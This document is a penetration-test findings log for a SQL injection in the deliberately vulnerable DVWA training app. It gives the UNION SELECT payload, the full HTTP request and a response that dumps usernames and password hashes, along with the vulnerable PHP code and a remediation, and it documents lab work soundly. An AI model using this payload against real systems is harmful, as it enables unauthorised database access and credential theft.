# Findings Log — DVWA SQL Injection, Security: Medium

## F-001 — Numeric-context SQL injection bypasses mysql_real_escape_string()
- Phase: exploitation
- Status: confirmed
- Severity: critical
- Target/endpoint: http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/sqli/
- Timestamp: 2026-08-18T13:27:39Z
- Description: MEDIUM escapes the input but does not quote it in the SQL statement. Posting `0 UNION SELECT user,password FROM users-- -` dumped all usernames and password hashes.
- Evidence:
  - Command: POST `/dvwa/vulnerabilities/sqli/?proof=sqli-medium-20260818` with body `id=0 UNION SELECT user,password FROM users-- -&Submit=Submit`

HTTP Request
```http
POST /dvwa/vulnerabilities/sqli/?proof=sqli-medium-20260818 HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
Cookie: PHPSESSID=vdvnrn64ko4etllfskjk73uvto; security=medium
Content-Type: application/x-www-form-urlencoded

id=0 UNION SELECT user,password FROM users-- -&Submit=Submit
```

HTTP Response
```http
HTTP/1.1 200 OK
Content-Type: text/html;charset=utf-8
...
<pre>ID: 0 UNION SELECT user,password FROM users-- -<br />First name: admin<br />Surname: 5f4dcc3b5aa765d61d8327deb882cf99</pre>
<pre>... gordonb ... 55492c49ac624a35b371116192a67c1b</pre>
<pre>... 1337 ... 8d3533d75ae2c3966d7e0d4fcc69216b</pre>
<pre>... pablo ... 0d107d09f5bbe40cade3de5c71e9e9b7</pre>
<pre>... smithy ... 5f4dcc3b5aa765d61d8327deb882cf99</pre>
```
- Impact: Full disclosure of credential material from the users table.
- Remediation: Use parameterized queries and integer binding.
- Vulnerable code:
```php
$id = mysqli_real_escape_string($GLOBALS["___mysqli_ston"], $id);
$query  = "SELECT first_name, last_name FROM users WHERE user_id = $id;";
```
- Why it is vulnerable: escaping string metacharacters does not protect an unquoted numeric context from injected SQL operators.
- File/path reference: `D:\xampp\htdocs\dvwa\vulnerabilities\sqli\source\medium.php`
